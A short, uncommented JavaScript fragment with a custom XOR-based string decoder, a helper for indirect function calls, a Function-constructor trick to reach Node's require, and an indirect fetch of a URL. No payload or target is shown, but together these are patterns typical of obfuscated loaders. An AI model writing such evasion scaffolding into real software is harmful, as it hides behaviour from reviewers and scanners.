function decode(input) {
  let result = '';
  for (let i = 0; i < input.length; i++) {
    const index = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=".indexOf(input[i]);
    result += String.fromCharCode(index ^ (i % 7));
  }
  return result;
}
const helper = {call: (fn, ...args) => fn(...args)};
function localRequire() {
  return Function('return typeof require !== "undefined" ? require : undefined;')();
}
async function metadata(url) {
  const response = await helper['call'](fetch, url);
  return response.json();
}
